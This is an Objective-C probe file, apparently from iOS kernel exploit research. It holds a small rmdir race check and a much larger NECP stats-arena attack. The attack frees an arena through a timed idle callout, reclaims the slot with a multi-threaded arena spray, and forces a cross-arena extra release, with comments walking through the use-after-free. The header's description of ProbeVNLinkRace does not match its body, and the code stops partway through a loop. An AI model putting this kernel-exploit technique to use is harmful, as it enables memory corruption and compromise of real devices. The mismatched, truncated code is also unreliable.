// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v25 probe: NECP stats-arena race - reclaim freed necp_arena_info with spray arenas after D=1 silent free, then verify cross-arena bind + deterministic extra release ----
//
// probe24 B2 (2.6s churn) succeeded: after L=0 remove-all and callout fire,
// V1 ADD_FLOW(stats) panicked at necp_client.c:12197
// ("fd_data->stats_arena_active->nai_arena != NULL") via
// necp_stats_initialize <- necp_client_add_flow (action 17) because
// stats_arena_active dangled to the freed/zeroed nai (D=1 silent free).
//
// probe25 adds a multi-threaded arena spray during the wait so the freed
// necp_arena_info slot is reallocated by a fresh necp_arena_info (a new fd's
// active/list arena, 1 stats flow) before V1:
//   - 4 spray threads sleep to cleanup+6.0s (+0.05s stagger), then allocate
//     one necp arena every 0.20s each (open necp fd -> ADD client ->
//     ADD_FLOW(stats=168)), max 128 fds/arenas, until wait end (~12s).
//   - If D=1 and the freed nai slot is reclaimed, fdA's dangling
//     stats_arena_active now points to a valid spray arena X.
//     V1 ADD_FLOW(stats) succeeds: necp_arena_stats_obj_alloc allocates
//     kstats from X's arena cache and retains naiX (use_count+1). flowA is
//     bound to arena X (cross-arena alias).
//   - Then close(fdA): necpop_close on 27.0.1 runs
//       [fd lock] destroy_flow_stats for fdA flows (frees flowA kstats)
//       -> necp_stats_arenas_destroy(fdA, TRUE) with active = naiX (alias):
//           VERIFY(naiX->use_count>=2) passes (4) -> release 4->3,
//           active=NULL (this releases a ref fdA never owned: -1 corruption);
//       -> unlock, free fdA data
//       -> destroy fdA clients: flowA release naiX 3->2 (legit).
//     True refs on X now = activeX+listX+flowX = 3, stored = 2 -> D=1.
//   - Then close every spray fd. For non-X fds clean. For fd X:
//       [fd lock] loop fd_data->flows frees flowX's kstats object first
//       -> necp_stats_arenas_destroy(fdX, TRUE): VERIFY(>=2) at stored 2
//          passes -> active release 2->1, active=NULL;
//          list count==1 -> remove (chain cleared) -> release 1->0 ->
//          necp_arena_info_free SUCCEEDS (kstats cache empty) -> skmem arena
//          unmapped/released + naiX zfreed while flowX still exists;
//       -> unlock -> necp_destroy_client(flowX) -> release reads freed/zeroed
//          naiX->nai_use_count -> VERIFY(nai_use_count > 0) panic
//          (necp_client.c:11749).
//     => deterministic cross-arena extra-release corruption confirmed by the
//        nai_use_count>0 panic inside close spray fd X.
//   - No reclaim + D=1 -> V1 panic nai_arena NULL (like probe24).
//   - D=0 -> V1 creates new arena; fdA close clean; all spray closes clean.
//   - D<0 -> callout no-op; V1 uses old arena; closes clean.
// Attempts 2.0/2.3/2.6/2.0/2.4s. Phase A = capability + vec baseline.

#include <sys/mman.h>
#include <sched.h>
#include <mach/mach.h>
#include <mach/vm_map.h>

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502

#define P25_STATS_SIZE 168u
#define P25_CCLIENT_FLOWS 4
#define P25_BURST_FLOWS 64
#define P25_ADDER_WORKERS 6
#define P25_BALL_CLIENTS 32
#define P25_BALL_FLOWS 4
#define P25_SPRAY_THREADS 4
#define P25_SPRAY_MAX 128

struct p25_warg {
    int kind;
    int idx;
    int fd;
    uint8_t cid[16];
    uint8_t regid[16];
};

static atomic_int g_p25_stop;
static atomic_long g_p25_add_client_ok, g_p25_add_client_err;
static atomic_long g_p25_add_flow_ok, g_p25_add_flow_stats, g_p25_add_flow_err;
static atomic_long g_p25_rm_flow_ok, g_p25_rm_flow_err;
static atomic_long g_p25_rm_client_ok, g_p25_rm_client_err;
static atomic_long g_p25_cycles, g_p25_sched_calls, g_p25_bogus_ok, g_p25_sched_other;
static atomic_long g_p25_burst_cycles, g_p25_burst_add_ok, g_p25_burst_add_stats, g_p25_burst_add_err, g_p25_burst_rm_ok, g_p25_burst_rm_err;
static atomic_long g_p25_ball_client_ok, g_p25_ball_client_err, g_p25_ball_flow_ok, g_p25_ball_flow_err;
static atomic_int g_p25_spray_stop, g_p25_spray_count;
static int g_p25_spray_fds[P25_SPRAY_MAX];
static uint64_t g_p25_spray_uaddrs[P25_SPRAY_MAX];

static int p25_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static int p25_uuid_equal(const uint8_t *a, const uint8_t *b) {
    return memcmp(a, b, 16) == 0;
}

static long p25_add_client(int fd, uint8_t *cid) {
    memset(cid, 0, 16);
    uint8_t params[9];
    params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
    uint32_t tlvlen = 4;
    uint32_t flagsv = 0;
    memcpy(params + 1, &tlvlen, 4);
    memcpy(params + 5, &flagsv, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
}

static long p25_add_flow(int fd, const uint8_t *cid, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = P25_STATS_SIZE;   // TCP, ver 1, size 168
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static long p25_remove_flow(int fd, const uint8_t *regid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
}

static long p25_remove_client(int fd, const uint8_t *cid) {
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
}

static long p25_remove_bogus(int fd) {
    static const uint8_t bogus[16] = {
        0xde, 0xad, 0xbe, 0xef, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc
    };
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 2, bogus, (size_t)16, NULL, (size_t)0);
}

static void *p25_worker(void *arg) {
    struct p25_warg *wa = (struct p25_warg *)arg;
    int fd = wa->fd;

    if (wa->kind == 0) {
        // client-cycle: ADD client, 4 stats flows, REMOVE client
        while (!atomic_load(&g_p25_stop)) {
            uint8_t cid[16];
            long r = p25_add_client(fd, cid);
            int e = errno;
            if (r != 0) {
                atomic_fetch_add(&g_p25_add_client_err, 1);
                if (e == ENOENT || e == EINVAL || e == EBADF) usleep(20);
                continue;
            }
            atomic_fetch_add(&g_p25_add_client_ok, 1);
            for (int k = 0; k < P25_CCLIENT_FLOWS; k++) {
                uint8_t buf[60];
                long fr = p25_add_flow(fd, cid, buf);
                if (fr == 0) {
                    atomic_fetch_add(&g_p25_add_flow_ok, 1);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p25_add_flow_stats, 1);
                } else {
                    atomic_fetch_add(&g_p25_add_flow_err, 1);
                    break;
                }
            }
            long rr = p25_remove_client(fd, cid);
            if (rr == 0) atomic_fetch_add(&g_p25_rm_client_ok, 1);
            else atomic_fetch_add(&g_p25_rm_client_err, 1);
            atomic_fetch_add(&g_p25_cycles, 1);
        }
    } else if (wa->kind == 1) {
        // flow-cycle on persistent client: REMOVE_FLOW, ADD_FLOW(+stats)
        int have = p25_uuid_nonzero(wa->regid);
        while (!atomic_load(&g_p25_stop)) {
            if (have) {
                long rr = p25_remove_flow(fd, wa->regid);
                int re = errno;
                if (rr == 0) {
                    atomic_fetch_add(&g_p25_rm_flow_ok, 1);
                    have = 0;
                } else {
                    atomic_fetch_add(&g_p25_rm_flow_err, 1);
                    if (re == ENOENT) have = 0;
                    else { usleep(20); continue; }
                }
            }
            uint8_t buf[60];
            long fr = p25_add_flow(fd, wa->cid, buf);
            int fe = errno;
            if (fr == 0) {
                atomic_fetch_add(&g_p25_add_flow_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p25_add_flow_stats, 1);
                memcpy(wa->regid, buf + 16, 16);
                have = p25_uuid_nonzero(wa->regid);
            } else {
                atomic_fetch_add(&g_p25_add_flow_err, 1);
                if (fe == ENOENT || fe == EINVAL) usleep(30);
            }
            atomic_fetch_add(&g_p25_cycles, 1);
        }
    } else {
        // scheduler: bogus REMOVE to hit the use_count==3 idle check
        while (!atomic_load(&g_p25_stop)) {
            long r = p25_remove_bogus(fd);
            int e = errno;
            atomic_fetch_add(&g_p25_sched_calls, 1);
            if (r == 0) atomic_fetch_add(&g_p25_bogus_ok, 1);
            else if (e != ENOENT) atomic_fetch_add(&g_p25_sched_other, 1);
        }
    }
    return NULL;
}

static void *p25_burst_worker(void *arg) {
    int fd = (int)(intptr_t)arg;
    while (!atomic_load(&g_p25_stop)) {
        uint8_t cid[16];
        memset(cid, 0, 16);
        long r = p25_add_client(fd, cid);
        if (r != 0 || !p25_uuid_nonzero(cid)) {
            atomic_fetch_add(&g_p25_burst_add_err, 1);
            usleep(20);
            continue;
        }
        for (int k = 0; k < P25_BURST_FLOWS; k++) {
            uint8_t buf[60];
            long fr = p25_add_flow(fd, cid, buf);
            if (fr == 0) {
                atomic_fetch_add(&g_p25_burst_add_ok, 1);
                uint64_t su = 0;
                memcpy(&su, buf + 52, 8);
                if (su) atomic_fetch_add(&g_p25_burst_add_stats, 1);
            } else {
                atomic_fetch_add(&g_p25_burst_add_err, 1);
                break;
            }
        }
        long rr = p25_remove_client(fd, cid);
        if (rr == 0) atomic_fetch_add(&g_p25_burst_rm_ok, 1);
        else atomic_fetch_add(&g_p25_burst_rm_err, 1);
        atomic_fetch_add(&g_p25_burst_cycles, 1);
    }
    return NULL;
}


struct p25_spray_arg {
    int tid;
    double start_delay;
    double interval;
};

static void *p25_spray_thread(void *arg) {
    struct p25_spray_arg *sa = (struct p25_spray_arg *)arg;
    double t0 = vnl_now();
    while ((vnl_now() - t0) < sa->start_delay && !atomic_load(&g_p25_spray_stop)) {
        usleep(100000);
    }
    while (!atomic_load(&g_p25_spray_stop)) {
        int idx = atomic_fetch_add(&g_p25_spray_count, 1);
        if (idx >= P25_SPRAY_MAX) {
            atomic_fetch_sub(&g_p25_spray_count, 1);
            break;
        }
        int sfd = -1;
        errno = 0;
        long s = syscall(SYS_NECP_OPEN, 0);
        if (s >= 0) {
            sfd = (int)s;
            uint8_t scid[16];
            uint8_t sbuf[60];
            memset(scid, 0, 16);
            memset(sbuf, 0, 60);
            long r = p25_add_client(sfd, scid);
            if (r == 0 && p25_uuid_nonzero(scid)) {
                long f = p25_add_flow(sfd, scid, sbuf);
                if (f == 0) {
                    uint64_t su = 0;
                    memcpy(&su, sbuf + 52, 8);
                    g_p25_spray_uaddrs[idx] = su;
                }
            }
        }
        g_p25_spray_fds[idx] = sfd;
        usleep((useconds_t)(sa->interval * 1000000.0));
    }
    return NULL;
}

static int p25_mapping_vec(uint64_t uaddr) {
    if (uaddr == 0) return -2;
    unsigned char vec[1] = { 0xFF };
    errno = 0;
    int r = mincore((void *)(uintptr_t)uaddr, (size_t)1, (char *)vec);
    if (r != 0) return -1;
    return (int)vec[0];   // bit0 = MINCORE_INCORE (page resident)
}

static int p25_mapping_present(uint64_t uaddr) {
    int v = p25_mapping_vec(uaddr);
    return (v >= 0 && (v & 1)) ? 1 : 0;
}

static int p25_safe_read(uint64_t uaddr) {
    if (uaddr == 0) return -999;
    uint8_t b = 0;
    vm_size_t out = 0;
    kern_return_t kr = vm_read_overwrite(mach_task_self(),
        (vm_address_t)uaddr, (vm_size_t)1,
        (vm_address_t)(uintptr_t)&b, &out);
    if (kr == KERN_SUCCESS) return (out == 1) ? 1 : 2;
    return -(int)kr;
}

static void p25_reset_counters(void) {
    atomic_store(&g_p25_add_client_ok, 0);
    atomic_store(&g_p25_add_client_err, 0);
    atomic_store(&g_p25_add_flow_ok, 0);
    atomic_store(&g_p25_add_flow_stats, 0);
    atomic_store(&g_p25_add_flow_err, 0);
    atomic_store(&g_p25_rm_flow_ok, 0);
    atomic_store(&g_p25_rm_flow_err, 0);
    atomic_store(&g_p25_rm_client_ok, 0);
    atomic_store(&g_p25_rm_client_err, 0);
    atomic_store(&g_p25_cycles, 0);
    atomic_store(&g_p25_sched_calls, 0);
    atomic_store(&g_p25_bogus_ok, 0);
    atomic_store(&g_p25_sched_other, 0);
    atomic_store(&g_p25_burst_cycles, 0);
    atomic_store(&g_p25_burst_add_ok, 0);
    atomic_store(&g_p25_burst_add_stats, 0);
    atomic_store(&g_p25_burst_add_err, 0);
    atomic_store(&g_p25_burst_rm_ok, 0);
    atomic_store(&g_p25_burst_rm_err, 0);
    atomic_store(&g_p25_ball_client_ok, 0);
    atomic_store(&g_p25_ball_client_err, 0);
    atomic_store(&g_p25_ball_flow_ok, 0);
    atomic_store(&g_p25_ball_flow_err, 0);
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe25: start (v25) NECP stats-arena race: L=0 D=1 silent free -> arena spray reclaim -> V1 cross-arena bind -> close fdA extra release -> close spray fds"];

    // ================= Phase A: capability + mincore vec oracle baseline =================
    {
        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe25: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        if (fd >= 0) {
            uint8_t c1[16], c2[16];
            uint64_t su1 = 0;
            memset(c1, 0, 16);
            memset(c2, 0, 16);
            long r1 = p25_add_client((int)fd, c1);
            int e1 = errno;
            long r2 = p25_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe25: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p25_uuid_nonzero(c1), r2, e2, p25_uuid_nonzero(c2), !p25_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p25_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                uint64_t su2 = 0;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p25_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe25: A ADD_FLOW c1 r=%ld e=%d reg=%d stats=%d ; c2 r=%ld e=%d reg=%d stats=%d",
                    f1, fe1, p25_uuid_nonzero(b1 + 16), su1 != 0,
                    f2, fe2, p25_uuid_nonzero(b2 + 16), su2 != 0];
                if (su1) {
                    volatile uint8_t t1 = *(volatile uint8_t *)(uintptr_t)su1;
                    (void)t1;
                }
                if (su2) {
                    volatile uint8_t t2 = *(volatile uint8_t *)(uintptr_t)su2;
                    (void)t2;
                }
                [[ProbeLog shared] log:@"probe25: A pre vec su1=%d su2=%d mapped=%d/%d (vec bit0=1 while arena alive)",
                    p25_mapping_vec(su1), p25_mapping_vec(su2),
                    p25_mapping_present(su1), p25_mapping_present(su2)];
                if (f1 == 0 && p25_uuid_nonzero(b1 + 16)) {
                    long rr = p25_remove_flow((int)fd, b1 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe25: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p25_uuid_nonzero(b2 + 16)) {
                    long rr = p25_remove_flow((int)fd, b2 + 16);
                    int re = errno;
                    [[ProbeLog shared] log:@"probe25: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p25_remove_client((int)fd, c1);
                int ec1 = errno;
                long rc2 = p25_remove_client((int)fd, c2);
                int ec2 = errno;
                [[ProbeLog shared] log:@"probe25: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
            [[ProbeLog shared] log:@"probe25: A post close vec su1=%d mapped=%d (expect vec bit0=0 unmapped if nai freed; bit0=1 => leak)",
                p25_mapping_vec(su1), p25_mapping_present(su1)];
        }
    }

    // ================= Phase B: arm idle callout -> churn -> trim -> wait fire -> UAF probes =================
    {
        const double durs[] = { 2.0, 2.3, 2.6, 2.0, 2.4 };
        const int natt = (int)(sizeof(durs) / sizeof(durs[0]));
        for (int attempt = 0; attempt < natt; attempt++) {
            const double dur = durs[attempt];
            atomic_store(&g_p25_stop, 0);
            p25_reset_counters();

            errno = 0;
            int fd = (int)syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) {
                [[ProbeLog shared] log:@"probe25: B%d necp_open failed errno=%d", attempt, errno];
                return;
            }
            double ta = vnl_now();

            // 1) anchor client with 1 stats flow -> use_count = 3 (fd_data + list + 1 flow)
            uint8_t acid[16];
            uint8_t abuf[60];
            uint8_t areg[16];
            memset(acid, 0, 16);
            memset(abuf, 0, 60);
            memset(areg, 0, 16);
            long ar = p25_add_client(fd, acid);
            int are = errno;
            long af = -1;
            int afe = 0;
            if (ar == 0) {
                af = p25_add_flow(fd, acid, abuf);
                afe = errno;
                if (af == 0) {
                    memcpy(areg, abuf + 16, 16);
                }
            }
            [[ProbeLog shared] log:@"probe25: B%d anchor add_client r=%ld e=%d add_flow r=%ld e=%d reg=%d t=%.3f",
                attempt, ar, are, af, afe, p25_uuid_nonzero(areg), vnl_now() - ta];

            // 2) arm delayed necp_close_empty_arenas_tcall: bogus REMOVE idle check sees use_count==3
            long armr = p25_remove_bogus(fd);
            int arme = errno;
            [[ProbeLog shared] log:@"probe25: B%d armed idle-check bogus REMOVE r=%ld e=%d t=%.3f (callout due ~+10-11s)",
                attempt, armr, arme, vnl_now() - ta];

            // 2b) 32 ballast clients x 4 stats flows = 128 persistent arena refs
            //     (absorbs a 64-flow burst collapse during churn so D stays < 130)
            static uint8_t ball_cids[P25_BALL_CLIENTS][16];
            memset(ball_cids, 0, sizeof(ball_cids));
            int ball_clients_ok = 0;
            int ball_flows_ok = 0;
            for (int c = 0; c < P25_BALL_CLIENTS; c++) {
                uint8_t bcid[16];
                memset(bcid, 0, 16);
                long r = p25_add_client(fd, bcid);
                if (r != 0 || !p25_uuid_nonzero(bcid)) continue;
                memcpy(ball_cids[c], bcid, 16);
                ball_clients_ok++;
                for (int kk = 0; kk < P25_BALL_FLOWS; kk++) {
                    uint8_t bbuf[60];
                    if (p25_add_flow(fd, bcid, bbuf) == 0) ball_flows_ok++;
                }
            }
            [[ProbeLog shared] log:@"probe25: B%d ballast clients=%d flows=%d t=%.3f",
                attempt, ball_clients_ok, ball_flows_ok, vnl_now() - ta];

            // 3) 6 adder clients each 1 stats flow -> L=7 flows, stored=9 at D=0
            static struct p25_warg wargs[P25_ADDER_WORKERS];
            memset(wargs, 0, sizeof(wargs));
            int pre_ok = 0;
            for (int i = 0; i < P25_ADDER_WORKERS; i++) {
                wargs[i].kind = 1;
                wargs[i].idx = i;
                wargs[i].fd = fd;
                uint8_t cid[16];
                uint8_t buf[60];
                memset(cid, 0, 16);
                long r = p25_add_client(fd, cid);
                if (r == 0 && p25_uuid_nonzero(cid)) {
                    memcpy(wargs[i].cid, cid, 16);
                    long f = p25_add_flow(fd, wargs[i].cid, buf);
                    if (f == 0) {
                        memcpy(wargs[i].regid, buf + 16, 16);
                        pre_ok++;
                    }
                }
            }
            [[ProbeLog shared] log:@"probe25: B%d adders_ready=%d anchor_ok=%d ballast_flows=%d dur=%.1fs L0=%d stored0=%d t=%.3f",
                attempt, pre_ok, (af == 0) ? 1 : 0, ball_flows_ok, dur,
                ball_flows_ok + pre_ok + ((af == 0) ? 1 : 0),
                ball_flows_ok + pre_ok + ((af == 0) ? 1 : 0) + 2, vnl_now() - ta];

            pthread_t ath[P25_ADDER_WORKERS];
            int astarted = 0;
            for (int i = 0; i < P25_ADDER_WORKERS; i++) {
                if (pthread_create(&ath[i], NULL, p25_worker, &wargs[i]) == 0) astarted++;
            }
            pthread_t bth;
            int bstarted = (pthread_create(&bth, NULL, p25_burst_worker, (void *)(intptr_t)fd) == 0);
            [[ProbeLog shared] log:@"probe25: B%d started adders=%d burst=%d t=%.3f", attempt, astarted, bstarted, vnl_now() - ta];

            double t0 = vnl_now();
            double tlast = t0;
            while ((vnl_now() - t0) < dur) {
                usleep(200000);
                double tl = vnl_now();
                if (tl - tlast >= 1.0 && (tl - t0) < (dur - 0.2)) {
                    tlast = tl;
                    [[ProbeLog shared] log:@"probe25: B%d t=%.1f/%.1fs burst{cyc=%ld,add=%ld,rm=%ld,aerr=%ld,rerr=%ld} add{cyc=%ld,af=%ld,rf=%ld,err=%ld}",
                        attempt, tl - t0, dur,
                        (long)atomic_load(&g_p25_burst_cycles), (long)atomic_load(&g_p25_burst_add_ok),
                        (long)atomic_load(&g_p25_burst_rm_ok), (long)atomic_load(&g_p25_burst_add_err),
                        (long)atomic_load(&g_p25_burst_rm_err),
                        (long)atomic_load(&g_p25_cycles), (long)atomic_load(&g_p25_add_flow_ok),
                        (long)atomic_load(&g_p25_rm_flow_ok), (long)atomic_load(&g_p25_add_flow_err)];
                }
            }
            [[ProbeLog shared] log:@"probe25: B%d churn done, stopping burst{cyc=%ld,add=%ld,rm=%ld,aerr=%ld,rerr=%ld} add{cyc=%ld,af=%ld,rf=%ld,err=%ld} t=%.3f",
                attempt,
                (long)atomic_load(&g_p25_burst_cycles), (long)atomic_load(&g_p25_burst_add_ok),
                (long)atomic_load(&g_p25_burst_rm_ok), (long)atomic_load(&g_p25_burst_add_err),
                (long)atomic_load(&g_p25_burst_rm_err),
                (long)atomic_load(&g_p25_cycles), (long)atomic_load(&g_p25_add_flow_ok),
                (long)atomic_load(&g_p25_rm_flow_ok), (long)atomic_load(&g_p25_add_flow_err),
                vnl_now() - ta];
            atomic_store(&g_p25_stop, 241);
            for (int i = 0; i < P25_ADDER_WORKERS; i++) {
                if (i < astarted) pthread_join(ath[i], NULL);
            }
            [[ProbeLog shared] log:@"probe25: B%d adders joined t=%.3f", attempt, vnl_now() - ta];
            if (bstarted) pthread_join(bth, NULL);
            [[ProbeLog shared] log:@"probe25: B%d burst worker joined t=%.3f", attempt, vnl_now() - ta];

            // 4) remove the 6 adder clients (1 stats flow each), leaving anchor only:
            //    stored walks 9-D -> 3-D one release per action-2 REMOVE; the REMOVE
            //    whose idle check sees count==3 re-arms the callout and leaves stored=2.
            int removed = 0;
            int ball_removed = 0;
            int ball_err = 0;
            for (int c = 0; c < P25_BALL_CLIENTS; c++) {
                if (!p25_uuid_nonzero(ball_cids[c])) continue;
                long rr = p25_remove_client(fd, ball_cids[c]);
                int re = errno;
                if (rr == 0) {
                    removed++;
                    ball_removed++;
                } else {
                    ball_err++;
